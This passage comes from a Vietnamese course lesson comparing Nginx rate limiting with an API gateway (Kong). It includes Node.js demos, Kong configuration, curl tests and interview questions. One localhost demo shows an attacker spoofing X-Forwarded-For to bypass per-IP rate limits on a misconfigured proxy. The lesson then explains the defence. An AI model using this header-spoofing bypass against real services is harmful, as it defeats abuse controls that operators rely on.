    res.end(JSON.stringify({ error: &#96;IP &#36;{clientIp} exceeded flat proxy limit (2/min)&#96; }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_CATALOG}&#36;{req.url}&#96;);
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Proxy-Limit-Key': &#96;ip:&#36;{clientIp}&#96;,
  });
  res.end(await upstream.text());
});

<span class="tok-comment">// 2. API Gateway: đếm theo consumer đã xác thực từ API key (mặc kệ IP giả mạo)</span>
const consumerCounters = new Map();
const apiGateway = http.createServer(async (req, res) =&gt; {
  const key = req.headers['x-api-key'];
  const auth = typeof key === 'string' ? CONSUMERS.get(key) : null;
  if (!auth) {
    res.writeHead(401, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Missing or invalid API key' }));
    return;
  }
  const count = (consumerCounters.get(auth.consumer) ?? 0) + 1;
  consumerCounters.set(auth.consumer, count);

  if (count &gt; auth.limit) {
    res.writeHead(429, {
      'Content-Type': 'application/json',
      'Retry-After': '60',
      'RateLimit-Limit': String(auth.limit),
      'RateLimit-Remaining': '0',
    });
    res.end(JSON.stringify({ error: &#96;Consumer &#36;{auth.consumer} hit plan quota (&#36;{auth.limit}/min)&#96; }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_CATALOG}&#36;{req.url}&#96;);
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Consumer-Id': auth.consumer,
    'RateLimit-Limit': String(auth.limit),
    'RateLimit-Remaining': String(auth.limit - count),
  });
  res.end(await upstream.text());
});

const listen = (s, p) =&gt; new Promise((ok) =&gt; s.listen(p, '127.0.0.1', ok));
const close = (s) =&gt; new Promise((ok) =&gt; (s.listening ? s.close(ok) : ok()));
const guard = setTimeout(() =&gt; process.exit(1), 15_000);
guard.unref();

try {
  await Promise.all([
    listen(catalogService, PORT_CATALOG),
    listen(plainProxy, PORT_PLAIN_PROXY),
    listen(apiGateway, PORT_API_GATEWAY),
  ]);

  console.log('=== A. Proxy gioi han theo IP &amp; cau hinh SAI tin X-Forwarded-For (2 req/min, cung NAT 203.0.113.10) ===');
  for (let i = 1; i &lt;= 2; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PLAIN_PROXY}/devices&#96;, {
      headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-free-01' },
    });
    console.log(&#96;partner-free #&#36;{i} =&gt; HTTP &#36;{r.status} (limitKey=&#36;{r.headers.get('x-proxy-limit-key')})&#96;);
  }
  const proBlocked = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PLAIN_PROXY}/devices&#96;, {
    headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-pro-99' },
  });
  console.log(&#96;partner-pro  #1 (cung IP NAT!) =&gt; HTTP &#36;{proBlocked.status} &#36;{await proBlocked.text()}&#96;);

  const spoofBypass = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PLAIN_PROXY}/devices&#96;, {
    headers: { 'x-forwarded-for': '198.51.100.77', 'x-api-key': 'key-free-01' },
  });
  console.log(&#96;Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP &#36;{spoofBypass.status} (vuot rao thanh cong!)&#96;);

  console.log('&#92;n=== B. API Gateway (gioi han theo consumer: free=2/min, pro=5/min) ===');
  for (let i = 1; i &lt;= 3; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_API_GATEWAY}/devices&#96;, {
      headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-free-01' },
    });
    console.log(&#96;partner-free #&#36;{i} =&gt; HTTP &#36;{r.status} remaining=&#36;{r.headers.get('ratelimit-remaining')} &#36;{r.status === 429 ? await r.text() : ''}&#96;.trim());
  }
  for (let i = 1; i &lt;= 2; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_API_GATEWAY}/devices&#96;, {
      headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-pro-99' },
    });
    console.log(&#96;partner-pro  #&#36;{i} (cung IP NAT!) =&gt; HTTP &#36;{r.status} remaining=&#36;{r.headers.get('ratelimit-remaining')}&#96;);
  }
  const spoofBlocked = await fetch(&#96;http://127.0.0.1:&#36;{PORT_API_GATEWAY}/devices&#96;, {
    headers: { 'x-forwarded-for': '198.51.100.77', 'x-api-key': 'key-free-01' },
  });
  console.log(&#96;Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP &#36;{spoofBlocked.status} &#36;{await spoofBlocked.text()}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(apiGateway), close(plainProxy), close(catalogService)]);
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</code></pre>
<div class="out">=== A. Proxy gioi han theo IP &amp; cau hinh SAI tin X-Forwarded-For (2 req/min, cung NAT 203.0.113.10) ===
partner-free #1 =&gt; HTTP 200 (limitKey=ip:203.0.113.10)
partner-free #2 =&gt; HTTP 200 (limitKey=ip:203.0.113.10)
partner-pro  #1 (cung IP NAT!) =&gt; HTTP 429 {"error":"IP 203.0.113.10 exceeded flat proxy limit (2/min)"}
Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP 200 (vuot rao thanh cong!)

=== B. API Gateway (gioi han theo consumer: free=2/min, pro=5/min) ===
partner-free #1 =&gt; HTTP 200 remaining=1
partner-free #2 =&gt; HTTP 200 remaining=0
partner-free #3 =&gt; HTTP 429 remaining=0 {"error":"Consumer partner-free hit plan quota (2/min)"}
partner-pro  #1 (cung IP NAT!) =&gt; HTTP 200 remaining=4
partner-pro  #2 (cung IP NAT!) =&gt; HTTP 200 remaining=3
Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP 429 {"error":"Consumer partner-free hit plan quota (2/min)"}</div>

<p>Cần phân biệt thật rõ ở Phần A: kẻ xấu vượt rào bằng <code>X-Forwarded-For</code> được <em>chỉ vì</em> <code>plainProxy</code> mô phỏng một proxy bị <strong>cấu hình sai</strong> (tin <code>X-Forwarded-For</code> của mọi client, tương đương đặt <code>set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For;</code> trong Nginx — lưu ý <code>real_ip_header</code> mặc định của Nginx là <code>X-Real-IP</code>, nên phải đi đủ cả cặp hai chỉ thị thì Nginx mới đọc <code>X-Forwarded-For</code>). Tệp <code>nginx.conf</code> mặc định ở trên dùng <code>&#36;binary_remote_addr</code> (IP kết nối TCP thật) nên <strong>không</strong> bị cách vượt này — tuy vậy, giới hạn phẳng theo IP vẫn làm <code>partner-pro</code> dính <code>429</code> oan khi <code>partner-free</code> dùng hết lượt của chung một IP NAT.</p>

<p><strong>Lớp 2 — Cấu hình Kong OSS <code>kong:3.9</code> (chế độ DB-less khai báo YAML) tương đương:</strong> ngoài đời thật, Kong gộp gọn cả ba vai trò trong một tệp YAML duy nhất — vừa làm reverse proxy, vừa cân bằng tải giữa các bản sao trong <code>upstreams</code>, vừa kiểm khoá <code>key-auth</code> và giới hạn lượt <code>rate-limiting</code> riêng cho từng <code>consumer</code> (dùng <code>policy: local</code> khi chạy một nút DB-less; đếm tập trung nhiều nút bằng Redis sẽ học ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-2-redis-cum">Bài 3.2</a>). Lưu ý: trang tài liệu <code>developer.konghq.com</code> hiện viết cho bản có giấy phép mới hơn (tới 3.17), nên khi chạy ảnh mã nguồn mở <code>kong:3.9</code> hãy dùng đúng các plugin OSS dưới đây.</p>

<p><strong>Bước bắt buộc trước khi gọi Kong:</strong> Demo 1 chạy xong là đóng hết mọi server. Nếu bạn chạy <code>curl</code> vào Kong với <code>kong.yml</code> trỏ <code>21424</code> và <code>21425</code> mà chưa bật sẵn backend, Kong sẽ trả <code>502 Bad Gateway</code> hoặc <code>503 Service Unavailable</code> thay vì <code>200</code>. Hãy bật trước script chạy mãi hai bản sao backend <code>chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs</code> ở một cửa sổ terminal riêng và để nó chạy:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs</span>
<span class="tok-comment">// Bật hai backend rooms-1 (21424) và rooms-2 (21425) chạy liên tục cho Kong kong.yml</span>
<span class="tok-comment">// Chạy với Node 22+: node chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs</span>
import http from 'node:http';

const HOST = process.env.HOST ?? '0.0.0.0';
const PORTS = [
  ['rooms-1', 21424],
  ['rooms-2', 21425],
];

const servers = PORTS.map(([replica, port]) =&gt; {
  const server = http.createServer((req, res) =&gt; {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      service: 'rooms-service',
      replica,
      path: req.url,
      consumer: req.headers['x-consumer-username'] ?? req.headers['x-consumer-id'] ?? null,
      available: true,
    }));
  });
  server.listen(port, HOST, () =&gt; {
    console.log(&#96;&#36;{replica} listening on http://&#36;{HOST}:&#36;{port}&#96;);
  });
  return server;
});

const shutdown = () =&gt; {
  for (const s of servers) s.close();
};
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);</code></pre>

<div class="callout warn"><p><strong>Lưu ý cho người dùng Docker trên Linux với <code>host.docker.internal</code>:</strong> Docker Desktop trên macOS và Windows tự ánh xạ <code>host.docker.internal</code>, còn Docker Engine trên Linux thì không. Trên Linux, bạn cần thêm <code>extra_hosts: ["host.docker.internal:host-gateway"]</code> vào service Kong trong <code>docker-compose.yml</code> (hoặc cờ <code>--add-host=host.docker.internal:host-gateway</code> khi dùng <code>docker run</code>), ĐỒNG THỜI backend chạy trên máy chủ Linux phải nghe trên địa chỉ mà container tới được (như <code>0.0.0.0</code>, không chỉ <code>127.0.0.1</code> — đó là lý do <code>03-rooms-backends.mjs</code> mặc định nghe <code>0.0.0.0</code>).</p></div>

<p><em>(Hai đoạn YAML Kong và lệnh <code>curl</code> dưới đây chưa chạy trên máy soạn — cần Docker và Kong 3.9 trên máy bạn; hành vi tương đương đã chạy thật ở Demo 1 và Demo 2 phía trên.)</em></p>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — Kong OSS 3.9 DB-less: Reverse Proxy + Upstream Load Balancer + Hạn mức theo gói</span>
<span class="tok-comment"># (đoạn này chưa chạy trên máy soạn — cần Docker; hành vi tương đương đã chạy ở Demo 1 &amp; 2)</span>
_format_version: "3.0"

upstreams:
  - name: rooms-upstream
    targets:
      - target: host.docker.internal:21424
        weight: 100
      - target: host.docker.internal:21425
        weight: 100

services:
  - name: rooms-service
    host: rooms-upstream
    routes:
      - name: rooms-route
        paths:
          - /api/rooms
        strip_path: true
    plugins:
      - name: key-auth

consumers:
  - username: partner-free
    keyauth_credentials:
      - key: key-free-01
    plugins:
      - name: rate-limiting
        config:
          minute: 2
          policy: local
  - username: partner-pro
    keyauth_credentials:
      - key: key-pro-99
    plugins:
      - name: rate-limiting
        config:
          minute: 5
          policy: local</code></pre>

<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: bật trước hai backend chạy liên tục rooms-1 (21424) và rooms-2 (21425)</span>
node chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs

<span class="tok-comment"># Terminal 2: sau khi bật kong:3.9 ở cổng proxy 8000 (cài ở Bài 0.2):</span>
<span class="tok-comment"># 1. Thiếu API key -&gt; Kong trả HTTP 401 ngay ở cửa, không chạm rooms-upstream</span>
curl -i http://127.0.0.1:8000/api/rooms/list

<span class="tok-comment"># 2. partner-free gọi 3 lần -&gt; lần 1 &amp; 2 trả HTTP 200; lần 3 trả HTTP 429</span>
<span class="tok-comment">#    kèm header RateLimit-Limit: 2, RateLimit-Remaining: 0 và Retry-After</span>
KEY_FREE_01=key-free-01
curl -i -H "apikey: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/rooms/list

<span class="tok-comment"># 3. partner-pro từ cùng một địa chỉ IP vẫn nhận HTTP 200 kèm RateLimit-Limit: 5</span>
KEY_PRO_99=key-pro-99
curl -i -H "apikey: &#36;KEY_PRO_99" http://127.0.0.1:8000/api/rooms/list</code></pre>

<p>Khi <code>03-rooms-backends.mjs</code> đang chạy cùng container Kong trên máy mình (ta sẽ dựng trọn bộ Docker Compose ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Bài 0.2</a>), các lệnh <code>curl</code> trên sẽ trả <code>401 Unauthorized</code> nếu thiếu header <code>apikey</code>, chia đều các lượt <code>200</code> sang hai target trong <code>rooms-upstream</code>, và tự gắn các header chuẩn <code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code>, <code>RateLimit-Reset</code> cùng <code>Retry-After</code> khi trả <code>429 Too Many Requests</code> theo chuẩn RFC 6585.</p>

<h3>Góc kẻ xấu, bài học từ sự cố thật và bảng chọn đúng tầng</h3>
<p>Mỗi tầng bạn vừa thấy ở Demo 1 và Demo 2 đều gắn với một rủi ro bảo mật hoặc vận hành rất thật:</p>
<ul>
  <li><strong>Góc kẻ xấu 1 — Giả mạo header <code>X-Forwarded-For</code> trước một proxy cấu hình sai:</strong> đúng như Demo 2 phần A vừa chứng minh, nếu một reverse proxy bị <em>cấu hình sai</em> để tin <code>X-Forwarded-For</code> từ mọi client (như đặt <code>set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For;</code> trong Nginx hoặc tự đọc thẳng header này trong code), kẻ xấu chỉ việc đổi IP giả trên mỗi request là vượt rào êm ru. Ngược lại, Nginx mặc định dùng <code>&#36;binary_remote_addr</code> đọc IP kết nối TCP thật nên không bị cách vượt này. <em>Cách phòng:</em> tuyệt đối không ghép <code>real_ip_header X-Forwarded-For;</code> với <code>set_real_ip_from 0.0.0.0/0;</code> — luôn đặt cặp <code>real_ip_header X-Forwarded-For;</code> (hoặc đúng header do proxy biên gán) đi cùng <code>set_real_ip_from</code> giới hạn chặt trong dải IP proxy biên đáng tin cậy (như Cloudflare), và gắn hạn mức API vào danh tính consumer đã xác thực (API key hoặc JWT) tại API Gateway.</li>
  <li><strong>Góc kẻ xấu 2 — Di chuyển ngang (lateral movement) trong mạng nội bộ không khoá:</strong> nhiều dự án chỉ khoá chặt cửa ngoài mà để các service bên trong gọi nhau trần trụi không cần kiểm danh tính ("lâu đài chỉ có tường ngoài"). Hễ kẻ xấu khai thác được một lỗi nhỏ ở một service phụ (như SSRF hoặc công cụ nội bộ hở) là gọi thẳng được tới mọi service khác. Trong Service Mesh thật, chứng chỉ mTLS xác minh danh tính bên gọi ngay lúc bắt tay TLS và luật phân quyền tường minh mới là thứ chặn Pod lạ bằng <code>403</code> (Demo 1 dòng 8 chỉ mô phỏng bước kiểm quyền đó bằng header). Kể cả khi chưa dùng Service Mesh, bạn vẫn phải khoá mạng riêng Docker, tường lửa và xác thực chặng nội bộ hoặc mTLS (thực hành ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-4-acl-mtls">Bài 2.4</a>).</li>
  <li><strong>Bài học từ sự cố thật — Meta mất kết nối toàn cầu (04/10/2021):</strong> theo chính bài kỹ thuật hậu kiểm của Meta (<em>"More details about the October 4 outage"</em>, 05/10/2021), một lệnh bảo trì định kỳ đã cắt đứt kết nối mạng xương sống, công cụ kiểm tra có lỗi nên không chặn được lệnh này, kéo theo hệ thống DNS tự rút toàn bộ quảng bá BGP. Bài học vận hành thật sự — áp dụng cho cả hạ tầng mạng lẫn cấu hình gateway/mesh dùng chung — là <strong>mọi thay đổi hạ tầng và cấu hình dùng chung phải qua bước kiểm tra tự động (chính công cụ kiểm tra cũng phải được thử nghiệm định kỳ), triển khai từng phần thay vì đẩy một lượt toàn hệ thống, và luôn giữ một đường quản trị dự phòng độc lập</strong> để đội vận hành vẫn cứu được hệ thống khi đường mạng hay mặt phẳng điều khiển chính bị cắt (phân tích sâu ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">Bài 8.1</a>).</li>
</ul>

<p>Dùng bảng dưới đây để chọn bộ tầng gọn nhất giải đúng bài toán hiện tại của bạn:</p>
<table>
  <thead>
    <tr><th>Quy mô &amp; tình huống hệ thống</th><th>Bộ tầng nên chọn</th><th>Vì sao KHÔNG thêm tầng thừa?</th></tr>
  </thead>
  <tbody>
    <tr><td>Một monolith trên 1 VPS (vd: cuongthai.com: Next.js + 1 backend Express)</td><td><strong>Nginx thuần</strong> (sau Cloudflare)</td><td>Một backend duy nhất chưa cần định tuyến đa service hay hệ thống plugin consumer.</td></tr>
    <tr><td>3–8 service trên Docker / VPS (vd: LabFlow: Node.js + Spring Boot + Thông báo, hoặc API bán gói Free/Pro)</td><td><strong>API Gateway (Kong 3.9)</strong> kiêm Load Balancing qua <code>upstream</code></td><td>Kong đã gánh luôn reverse proxy + cân bằng tải + xác thực + hạn mức; thêm Service Mesh là quá tải vô ích.</td></tr>
    <tr><td>5–20 service trên Kubernetes có khách API bên ngoài</td><td><strong>Kubernetes Ingress / Gateway API</strong> chạy bằng <strong>API Gateway controller</strong> (vd: Kong Ingress Controller)</td><td>Khỏi phải chồng hai lớp cổng Bắc–Nam rời nhau mà vẫn dùng đúng chuẩn YAML của K8s.</td></tr>
    <tr><td>30+ microservice nhiều ngôn ngữ, nhiều đội, yêu cầu tuân thủ chặt</td><td><strong>API Gateway (Bắc–Nam)</strong> + <strong>Service Mesh — Istio / Linkerd (Đông–Tây)</strong></td><td>Lúc này quy mô đủ lớn để đổi chi phí RAM/CPU sidecar lấy mTLS tự động và kiểm soát đồng nhất tầng trong.</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chồng đủ Reverse Proxy + API Gateway + Ingress + Service Mesh "cho giống sơ đồ Big Tech."</strong> Mỗi chặng proxy thừa đều cộng thêm độ trễ đuôi, ngốn thêm RAM trên từng nút, và biến một lỗi header đơn giản ("ai đã nuốt mất <code>Cache-Control</code> hay sửa <code>X-Forwarded-For</code>?") thành cuộc truy tìm xuyên bốn tầng. Hãy giữ nguyên tắc tầng tối thiểu cần thiết: chỉ thêm một tầng khi nỗi đau thực tế ép bạn phải thêm.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Mọi cấu hình cổng và lưới nằm trong Git, bắt buộc có người review:</strong> dù là <code>nginx.conf</code>, <code>kong.yml</code> (qua <code>decK</code>), <code>HTTPRoute</code> của Kubernetes hay luật Istio, không ai bấm sửa tay trực tiếp trên production.</li>
  <li><strong>Chạy thử toàn bộ chuỗi tầng trên staging trước:</strong> chạy kiểm tra khói (smoke test) qua đúng tổ hợp proxy/gateway trên môi trường thử để lỗi cắt đường dẫn hay viết đè header bị chặn trước khi lên bản thật.</li>
  <li><strong>Không bao giờ mở mặt phẳng quản trị ra Internet:</strong> Kong Admin API (<code>8001</code>/<code>8444</code> — mặc định chỉ nghe <code>127.0.0.1</code>) và control plane của Service Mesh luôn nằm trong mạng quản trị riêng sau VPN và phân quyền RBAC.</li>
  <li><strong>Gắn hạn mức vào thông tin xác thực thu hồi được theo từng khách:</strong> mỗi app, đối tác có một khoá hoặc client OAuth2 riêng thay vì chỉ chặn theo IP vốn hay gãy sau NAT chung.</li>
  <li><strong>Đo độ trễ p95 và tỉ lệ lỗi 5xx tách theo từng chặng và từng route:</strong> nhìn biểu đồ tách riêng giữa proxy biên, API Gateway và upstream giúp trực sự cố biết ngay <code>502</code>/<code>504</code> do cửa hay do một service cụ thể đang chậm.</li>
  <li><strong>Viết sẵn tiêu chí quay lui trước khi nhích canary:</strong> dù chia 5% tải bằng trọng số target trong Kong, <code>HTTPRoute</code> của Gateway API hay Istio, đội luôn chốt sẵn ngưỡng 5xx/độ trễ để kéo về 0% ngay nếu bất thường.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>[Intern / Fresher] "Reverse proxy, Load balancer và API Gateway đều nhận HTTP rồi chuyển tiếp — phân biệt ba thứ này bằng một ví dụ thực tế?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Reverse proxy đứng ở biên che máy chủ nội bộ và kết thúc HTTPS (ví dụ tách <code>/web</code> và <code>/api</code>); Load balancer chia tải giữa các bản sao giống hệt nhau của MỘT service (<code>rooms-1</code>, <code>rooms-2</code>) và bỏ qua bản sao chết; API Gateway chia đường tới NHIỀU service khác nhau (<code>rooms</code> vs <code>bookings</code>) đồng thời kiểm API key/JWT, áp hạn mức theo khách và cache.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Một phần mềm như Kong hay Nginx có thể đóng đồng thời nhiều vai trong ba vai đó không?"
    <br /><em>Lỗi hay gặp:</em> Tưởng Load Balancer và API Gateway luôn là hai hộp phần cứng tách rời thay vì những vai trò logic mà một công cụ như Kong có thể đảm nhận cùng lúc.</li>
  <li><strong>[Fresher → 1–2 năm] "Nginx đã có <code>proxy_pass</code>, <code>upstream</code> và <code>limit_req</code> rồi — tại sao nhiều đội vẫn dùng thêm Kong hoặc AWS API Gateway?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Thực ra Nginx thuần vẫn đếm lượt theo header/khoá được bằng <code>limit_req_zone &#36;http_apikey</code> kết hợp <code>map</code> và nhiều zone, nhưng nó không có đối tượng consumer — ta phải tự khai danh sách khoá và gói trong <code>map</code>, tự viết phần kiểm khoá, sửa tệp rồi reload mỗi khi thay đổi, và phải tự gắn thêm Lua/dịch vụ phụ nếu cần kiểm JWT chuẩn hoặc đo đạc theo đối tác. API Gateway cung cấp sẵn đối tượng consumer, plugin khoá/JWT (vd: plugin <code>jwt</code> của Kong kèm <code>claims_to_verify: [exp]</code>), metric/log theo consumer, và — khi chạy với cơ sở dữ liệu như PostgreSQL — cho thu hồi khoá qua Admin API không cần sửa tệp (chế độ DB-less vẫn sửa rồi nạp lại <code>kong.yml</code> qua <code>/config</code> hoặc <code>kong reload</code>).
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Điều gì xảy ra nếu hai khách hàng ngồi chung một IP NAT công ty mà bạn chỉ bật <code>limit_req</code> theo IP trên Nginx?"
    <br /><em>Lỗi hay gặp:</em> Nói "Nginx chậm hơn Kong" hoặc "Nginx chỉ đếm được theo IP" — ngược lại, chính Kong chạy trên nền OpenResty/Nginx và Nginx vẫn truyền biến header vào <code>limit_req_zone</code> được; khác biệt nằm ở mô hình quản trị đối tượng consumer sẵn có.</li>
  <li><strong>[1–2 năm] "Trên Kubernetes đã có Ingress thì còn cần API Gateway nữa không? Kubernetes Gateway API sinh ra để giải quyết vấn đề gì của Ingress?"</strong>
    <br /><em>Câu trả lời mẫu:</em> <code>Ingress</code> chuẩn chỉ có luật host/path/TLS cơ bản nên mỗi controller phải tự chế annotation riêng không tương thích nhau. <code>Gateway API</code> chuẩn hoá việc định tuyến giàu tính năng hơn (khớp header, chia trọng số, tách vai trò vận hành và dev). Dù vậy, quản trị API đầy đủ (consumer, khoá, gói hạn mức) vẫn cần API Gateway — trên K8s nhiều đội chạy luôn Kong làm Ingress/Gateway API Controller thay vì dựng hai lớp cổng riêng.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Chỉ cần <code>kubectl apply</code> một tệp YAML <code>Ingress</code> là lưu lượng tự vào được Pod chưa?"
    <br /><em>Lỗi hay gặp:</em> Quên rằng <code>Ingress</code> chỉ là đặc tả khai báo — không có Ingress Controller chạy trong cụm thì tệp YAML đó không có tác dụng gì.</li>
  <li><strong>[3+ năm / System Design] "Hệ thống có 40 microservices trên Kubernetes đã cài Istio Service Mesh — liệu có bỏ luôn API Gateway được không?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Thường là không. Istio giải quyết lưu lượng Đông–Tây giữa các service nội bộ (mTLS, danh tính SPIFFE, retry nội bộ, telemetry), còn API Gateway lo biên Bắc–Nam cho khách bên ngoài (đối tượng consumer, API key theo đối tác, OAuth2/OIDC, gói hạn mức, response cache, thống kê đối tác). Dù Istio có Ingress Gateway cho định tuyến đầu vào cơ bản, hệ thống mở API cho bên ngoài vẫn giữ API Gateway ở cửa và giao phần nội bộ cho Service Mesh.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Nếu cho mọi cuộc gọi Đông–Tây nội bộ vòng ngược ra đi qua API Gateway công khai thì hỏng những gì?"
    <br /><em>Lỗi hay gặp:</em> Đề xuất cài Service Mesh cho một đội nhỏ 3 service, hoặc nhầm rằng Istio thay luôn tầng quản trị sản phẩm API.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code> và kiểm đủ 8 dòng kết quả. Xác nhận dòng 4 in <code>lbCalls: 2 -&gt; 2</code> (Gateway chặn trước khi chạm LB) và dòng 7 in <code>meshRetries: 1</code>.</li>
    <li>Mở tệp <code>chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code>, thử thêm tạm <code>'spiffe://labflow.internal/ns/dev/sa/unknown-pod'</code> vào tập <code>ALLOWED_MESH_CALLERS</code>, chạy lại để thấy dòng 8 đổi từ <code>403</code> sang <code>200</code>, rồi hoàn tác lại như cũ để khôi phục chặn zero-trust.</li>
    <li>Chạy <code>node chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</code>, sau đó thêm consumer thứ ba <code>'key-vip-01'</code> với <code>limit: 10</code> vào <code>CONSUMERS</code> và gửi 3 request từ đúng IP NAT <code>203.0.113.10</code> ngay sau khi <code>partner-free</code> đã bị chặn <code>429</code>.</li>
    <li>Vẽ ra giấy (hoặc ghi vào tệp <code>NOTES.md</code> của dự án xuyên suốt) xem hệ thống bạn chọn ở Mục 0 thật sự cần tầng nào trong 4 tầng hiện tại, kèm 1 câu bảo vệ vì sao bạn <em>chưa</em> cài Service Mesh.</li>
  </ol>
  <p><strong>Đạt khi:</strong> cả hai script Node chạy xong với mã thoát <code>0</code>, consumer VIP bạn tự thêm nhận <code>HTTP 200</code> với <code>remaining=9, 8, 7</code> từ đúng IP NAT đó trong khi <code>partner-free</code> vẫn bị <code>429</code>, và bạn đã ghi xong 1 câu chốt kiến trúc vào <code>NOTES.md</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Reverse Proxy (máy chủ đại diện ngược)</span><span class="v">Máy chủ đứng ở biên che địa chỉ backend nội bộ, kết thúc TLS và chuyển tiếp HTTP mà không quản lý khách hàng API.</span></div>
  <div class="kv"><span class="k">Load Balancer (bộ cân bằng tải)</span><span class="v">Thành phần phân phối request đều giữa các bản sao giống hệt nhau của cùng một service và bỏ qua bản sao hỏng.</span></div>
  <div class="kv"><span class="k">API Gateway (cổng API)</span><span class="v">Cổng vào Bắc–Nam gộp chia đường tới nhiều service với xác thực, hạn mức theo consumer, cache và quan sát.</span></div>
  <div class="kv"><span class="k">North–South traffic (lưu lượng Bắc–Nam)</span><span class="v">Lưu lượng đi qua biên ngoài giữa client bên ngoài (web, mobile, đối tác) và hệ thống backend.</span></div>
  <div class="kv"><span class="k">East–West traffic (lưu lượng Đông–Tây)</span><span class="v">Lưu lượng đi ngang giữa các service nội bộ với nhau bên trong mạng riêng hoặc cụm máy chủ.</span></div>
  <div class="kv"><span class="k">Kubernetes Ingress &amp; Gateway API (cổng vào cụm Kubernetes)</span><span class="v">Tài nguyên YAML khai báo cách lưu lượng HTTP/HTTPS đi từ ngoài vào cụm K8s, được thực thi bởi Ingress/Gateway controller.</span></div>
  <div class="kv"><span class="k">Service Mesh — Sidecar &amp; Ambient (lưới dịch vụ)</span><span class="v">Lớp hạ tầng (Istio, Linkerd) tự động hoá mTLS, retry và đo đạc Đông–Tây bằng sidecar proxy cạnh mỗi Pod hoặc chế độ ambient không sidecar của Istio (<code>ztunnel</code> + <code>waypoint</code>).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li><strong>Bốn vai trò tách bạch:</strong> Reverse Proxy giữ biên HTTP; Load Balancer chia tải giữa các bản sao giống nhau của một service; API Gateway quản trị chính sách API chiều Bắc–Nam cho nhiều service; Service Mesh bảo mật và ổn định giao tiếp chiều Đông–Tây bên trong cụm.</li>
  <li><strong>Nginx thuần đủ dùng rất lâu cho monolith</strong> (như cuongthai.com) và vẫn đếm theo header/khoá được bằng <code>map</code> + nhiều <code>limit_req_zone</code> — nhưng bắt đầu đuối khi bạn cần đối tượng consumer, kiểm JWT sẵn, đo đạc/log theo đối tác hay thu hồi khoá qua Admin API không cần sửa tệp (chỉ có ở gateway chạy kèm cơ sở dữ liệu như Kong + PostgreSQL; chế độ DB-less vẫn phải sửa và nạp lại <code>kong.yml</code> qua <code>/config</code> hoặc <code>kong reload</code>).</li>
  <li><strong>Kong OSS <code>kong:3.9</code> chạy trên nền OpenResty/Nginx</strong>, gom gọn Reverse Proxy, cân bằng tải <code>upstream</code> và các plugin API Gateway trong cùng một tệp YAML khai báo.</li>
  <li><strong>Kubernetes Ingress chỉ là đặc tả YAML</strong> cần có Ingress Controller chạy kèm (lưu ý: dự án cộng đồng <code>kubernetes/ingress-nginx</code> đã ngừng bảo trì từ 03/2026 — phân biệt với NGINX Ingress Controller của F5); <strong>Gateway API</strong> là thế hệ kế nhiệm chuẩn hoá định tuyến giàu tính năng hơn.</li>
  <li><strong>Istio và Linkerd sinh ra cho tầng Đông–Tây</strong> (mTLS tự động, danh tính workload, retry nội bộ) qua sidecar proxy — hoặc không dùng sidecar ở chế độ ambient của Istio (ổn định từ 1.24) — bổ trợ cho API Gateway ở quy mô lớn chứ không thay thế cổng API, và là thừa thãi với đội nhỏ.</li>
